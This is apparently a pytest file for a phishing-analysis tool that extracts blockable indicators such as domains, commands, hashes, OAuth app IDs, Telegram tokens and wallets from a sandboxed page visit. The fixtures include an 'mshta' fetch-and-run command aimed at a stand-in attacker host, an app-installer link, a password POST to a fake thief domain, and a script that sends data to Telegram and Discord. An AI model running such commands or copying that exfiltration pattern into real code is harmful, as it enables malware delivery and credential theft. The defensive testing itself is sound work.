"""What a scan hands to the analyst to block and to search for."""

from __future__ import annotations

import base64

import pytest

from socbox.config import load_config
from socbox.indicators import collect
from socbox.models import FileDownloadInfo
from socbox.visit import Download, Request, Screen, Visit

CONFIG = load_config()
PASSWORD = CONFIG["interaction"]["password"]


def _visit(*urls: str, html: str = "", **more) -> Visit:
    """A visit that went over *urls*. The last one is the landing page."""
    return Visit(
        urls[0], screens=[Screen("", urls[-1], "", html)],
        hops=[Request("GET", url, "document") for url in urls], **more,
    )


def _rows(visit: Visit, file: FileDownloadInfo | None = None) -> dict[tuple[str, str], str]:
    return {(i["kind"], i["value"]): i["note"] for i in collect(visit, file, CONFIG)}


def test_every_domain_of_the_way_and_the_password_thief() -> None:
    visit = _visit("https://click.tracker-a.com/1", "https://hop-b.net/", "https://x.evil-c.org/")
    visit.screens.append(Screen('Clicked "Next"', "https://login.evil-d.org/s", "", ""))
    visit.requests.append(Request(
        "POST", "https://api.thief-e.com/save?x=1", "fetch", body=f"p={PASSWORD}"))
    rows = _rows(visit)
    assert [v for _, v in rows] == [
        "tracker-a.com", "hop-b.net", "evil-c.org", "evil-d.org", "thief-e.com"]
    assert "The link" in rows["domain", "tracker-a.com"]
    assert "x.evil-c.org" in rows["domain", "evil-c.org"]
    assert 'Clicked "Next"' in rows["domain", "evil-d.org"]
    assert "made-up password" in rows["domain", "thief-e.com"]


def test_known_brands_are_never_listed() -> None:
    visit = _visit("https://evil.com/", "https://www.microsoft.com/en-us/")
    visit.screens.append(Screen("Clicked", "https://login.microsoftonline.com/x", "", ""))
    assert list(_rows(visit)) == [("domain", "evil.com")]
    assert _rows(_visit("https://github.com/")) == {}


@pytest.mark.parametrize(("url", "value", "shared"), [
    ("https://a.b.evil.pages.dev/x", "evil.pages.dev", "pages.dev"),
    ("https://shop.weebly.com/", "shop.weebly.com", "weebly.com"),
    ("https://evil.azurewebsites.net/", "evil.azurewebsites.net", "azurewebsites.net"),
    ("https://acc.blob.core.windows.net/c/x.html", "acc.blob.core.windows.net",
     "blob.core.windows.net"),
])
def test_on_a_free_host_block_the_full_name(url, value, shared) -> None:
    note = _rows(_visit(url))["host", value]
    assert f"publish on {shared}" in note and "not the domain" in note


@pytest.mark.parametrize("url", [
    "https://bit.ly/3xYz", "https://docs.google.com/forms/d/e/abc/viewform",
    "https://contoso-my.sharepoint.com/:b:/g/personal/x", "https://t.co/abc",
    "https://s3.amazonaws.com/bucket/login.html",
    "https://raw.githubusercontent.com/u/r/main/x.ps1",
    "https://u1.ct.sendgrid.net/ls/click?upn=abc",
])
def test_on_a_shared_service_block_the_address(url) -> None:
    rows = _rows(_visit(url + "#victim@corp.com"))
    assert list(rows) == [("url", url)]
    assert "not the domain" in rows["url", url]


def test_an_ip_address_as_host() -> None:
    assert list(_rows(_visit("http://203.0.113.7:8080/a"))) == [("ip", "203.0.113.7")]
    assert list(_rows(_visit("http://[2001:db8::1]/a"))) == [("ip", "2001:db8::1")]


def test_the_file_and_the_command() -> None:
    visit = _visit("https://evil.com/", clipboard=["mshta https://load.evil-two.com/a.hta\n # ok"],
                   external_apps=["ms-appinstaller:?source=https://evil-three.com/a.msix",
                                  "mailto:me@corp.com"])
    visit.downloads.append(Download("a.zip", "blob:https://cdn.evil-four.com/1-2"))
    file = FileDownloadInfo(True, filename="a.zip", sha256="b" * 64)
    rows = _rows(visit, file)
    assert ("command", "mshta https://load.evil-two.com/a.hta # ok") in rows
    assert {("file", "a.zip"), ("sha256", "b" * 64), ("domain", "evil-two.com"),
            ("domain", "evil-three.com"), ("domain", "evil-four.com")} <= set(rows)
    assert not any("mailto" in value for _, value in rows)


def test_a_consent_link_names_the_app_not_microsoft() -> None:
    link = ("https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id="
            "11111111-1ab0-4000-8000-000000000000&redirect_uri=https%3A%2F%2Fapp.evil.com%2Fcb")
    assert set(_rows(_visit(link))) == {
        ("app id", "11111111-1ab0-4000-8000-000000000000"), ("domain", "evil.com")}
    office = link.replace("app.evil.com", "www.office.com")
    assert _rows(_visit(office)) == {}


def test_telegram_discord_and_wallets_in_the_source() -> None:
    token = "123456789:" + "A" * 35
    html = (
        f"<script>fetch('https://api.telegram.org/bot{token}/sendMessage?chat_id=-100200300')"
        f";fetch('https://discord.com/api/webhooks/123456789012345678/{'k' * 60}')</script>"
        "0x52908400098527886E0F7030069857D2E4169EE7 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa "
        "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNb"
    )
    rows = _rows(_visit("https://evil.com/", html=html))
    assert "-100200300" in rows["telegram", token]
    assert any(kind == "webhook" for kind, _ in rows)
    assert [v for k, v in rows if k == "wallet"] == [
        "0x52908400098527886E0F7030069857D2E4169EE7", "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"]


def test_hostile_input_is_bounded() -> None:
    noise = base64.b64encode(bytes(range(256)) * 2000).decode()
    visit = _visit("https://evil.com/", "https://[bad/", html=noise * 3, clipboard=["x" * 9999])
    visit.hops += [Request("GET", f"https://evil{n}.com/", "document") for n in range(500)]
    rows = collect(visit, None, CONFIG)
    assert len(rows) <= 60 and all(len(r["value"]) <= 500 and len(r["note"]) <= 500 for r in rows)
